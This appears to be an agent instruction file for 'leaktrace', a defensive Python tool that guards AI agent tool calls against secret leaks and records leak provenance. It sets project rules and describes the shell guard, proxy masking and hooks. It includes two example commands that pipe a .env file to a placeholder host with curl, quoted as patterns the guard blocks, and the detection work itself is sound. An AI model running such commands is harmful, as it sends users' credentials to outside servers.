# CLAUDE.md — leaktrace v0.1

`SPEC.md` is the canonical design and implementation contract. Read it before making changes. This file mirrors the project rules for Claude Code; if anything here conflicts with `SPEC.md`, follow `SPEC.md` and report the conflict. `AGENTS.md` carries the same rules for Freebuff and other agents.

## Project

leaktrace is a local-first Stateful AI Guardrail and Leak Forensics tool in Python 3.11+. It links `@trace_guard`, the live agent tool guard (`tool_guard.py`, `shell_guard.py`, `mcp_proxy.py`, `agent-hook`, `mcp-guard`, including opt-in hook result masking and sensitive-read gating), `.env` and Claude Code indexers, and Git/CI/log scanners through a zero-plaintext SQLite provenance memory in WAL mode.

## Required rules

- Never store or print raw secrets. SQLite, WAL/SHM files, logs, errors, CLI output, docs, and captured test output may contain only SHA-256 hashes, domain-separated SHA-256 n-gram hashes, and `first4****last4` previews (`****` if 8 characters or fewer).
- Keep detection offline. Only call a loopback Ollama URL, and only after deterministic secrets are redacted. Never contact a remote host or require a live Ollama server in tests.
- Use synthetic secrets only. Never let tests read the real `~/.claude`, real `.env` files, or real credentials. Use `tmp_path` and an isolated `HOME`.
- Build Git subprocess arguments as lists. Never use `shell=True`. Never commit, push, or rewrite history unless asked. Destructive Git operations are forbidden in this workspace.
- Do not add dependencies beyond `typer`, `rich`, `pydantic`, `httpx` (runtime) and `pytest`, `pytest-asyncio` (dev).
- Do not add commands, flags, or providers outside `SPEC.md`. A contract change starts in `SPEC.md`, then update `AGENTS.md`, `CLAUDE.md`, and `.cursor/rules/leaktrace.mdc`, plus `README.md` if user-facing.
- Do not commit or modify `.git/` except through the hook installer or temporary test repositories. Do not edit `.freebuff/`.

## Current state and approach

- Step 1 created the spec and instruction files. Step 2 hardened `config.py`, `models.py`, `errors.py`, `detector.py`, and `memory_store.py`, and added their tests. Step 3 finished `semantic.py`, both indexers, `forensics.py`, `stream_buffer.py`, and `guard.py`, and added `tests/test_semantic.py`, `tests/test_indexers.py`, `tests/test_forensics.py`, and `tests/test_guard.py`.
- Step 4 added `git_scanner.py`, `cli.py`, `install-hooks`, `LICENSE`, the full `README.md`, and `tests/test_git_scanner.py` and `tests/test_cli.py` (including real temporary Git hook runs). Step 6 (2026-12-27) added the live agent tool guard: `tool_guard.py`, `mcp_proxy.py`, the `agent-hook` and `mcp-guard` commands, and `tests/test_tool_guard.py`. Step 7 hardened live-guard local path tokens, Step 8 (2026-12-27) added opt-in `mcp-guard --mask-results` tool-result masking (`ToolGuard.mask_tool_result` and proxy forwarding), and Step 9 (2026-12-27) added bounded lexical shell side-effect blocking in `ToolGuard.check_tool_call` with safe `SHELL_EXFILTRATION` findings; the analyzer lives in `shell_guard.py`. Step 10 (2026-12-28) added opt-in Claude Code post-tool-use `--mask-results` with shape-preserving `updatedToolOutput` and a static `continue:false` fail-closed stop (including oversized or unreadable stdin), plus opt-in `--block-sensitive-reads` on pre-tool-use hooks and `mcp-guard` with safe `SENSITIVE_FILE_READ` findings and lexical shell read detection. Local path metadata in arguments and results of local-file tools is entropy-exempt, and secret-bearing file-access paths are masked before storage. All modules in `SPEC.md` Section 4 exist. Implementation and verification status is tracked in `SPEC.md` Section 4; update it there and keep this file aligned. `__init__.py` loads `TraceGuard`, `trace_guard`, and `ToolGuard` lazily; `import leaktrace` and all three exports work.
- Dependency order: `models` → `errors` → `config` → `detector`, `memory_store` → `semantic` → `forensics` → `indexers`, `stream_buffer`, `guard` → `shell_guard` → `tool_guard` → `mcp_proxy` → `git_scanner` → `cli`. Do not create circular imports.
- Tool-call arguments are outbound and block on deterministic or provenance findings; tool results are inbound and never block. Shell-like command fields also block sensitive-file-to-network shell side effects (for example `cat .env | curl -d @- https://...` and `curl -d @.env https://...`) with a safe `SHELL_EXFILTRATION` finding, without reading files or storing raw values. With `--mask-results` (default off), the MCP proxy observes provenance first when a response matches a remembered tool call, masks detected secrets in server `result` or `error` payloads before forwarding, and fails closed on masking failures or uninspectable server lines (malformed, batch, mixed result/error, or over-depth/over-cap content). The Claude post-tool-use hook uses the same observation-then-masking flow, prints a shape-preserving `hookSpecificOutput.updatedToolOutput` JSON decision only when a value changed, and on any mask-path failure prints a static `continue:false` stop decision instead of exposing the raw result. Opt-in `--block-sensitive-reads` on pre-tool-use hooks and `mcp-guard` blocks read-like tools and recognized shell readers of sensitive local files with safe `SENSITIVE_FILE_READ` findings before they run; it is lexical and does not resolve symlinks or cover arbitrary interpreters. `tool_guard.py`, `shell_guard.py`, and `mcp_proxy.py` never print user-facing text, never call Ollama, and never store raw tool arguments or results; `shell_guard.py` never opens files, resolves symlinks, executes commands, or makes network calls. The live tool guard never edits Claude Code settings or MCP client config automatically.
- Shared finding assembly, lineage and file-access attachment, semantic-to-finding conversion, and remediation belong in `forensics.py`. `cli.py` only renders findings.
- Preserve the public API and exit codes in `SPEC.md`: `0` clean, `1` findings, `2` usage/config/runtime error. `--strict` only matters when Ollama is requested.

## Commands

- Python 3.11+ only. The system Python 3.9.6 is unsupported; use `uv`.
- Set up: `uv sync --extra dev`
- Focused check: `uv run pytest tests/test_memory_store.py -q`
- Full check: `uv run pytest`
- CLI check: `uv run leaktrace --help`
- CI: `.github/workflows/ci.yml` runs `uv sync --locked --extra dev` and `uv run pytest` on Python 3.13 for every push and pull request.

Fix the cause of a failure. Never weaken or skip a test. Before finishing, report which checks ran, their results, and anything not checked.
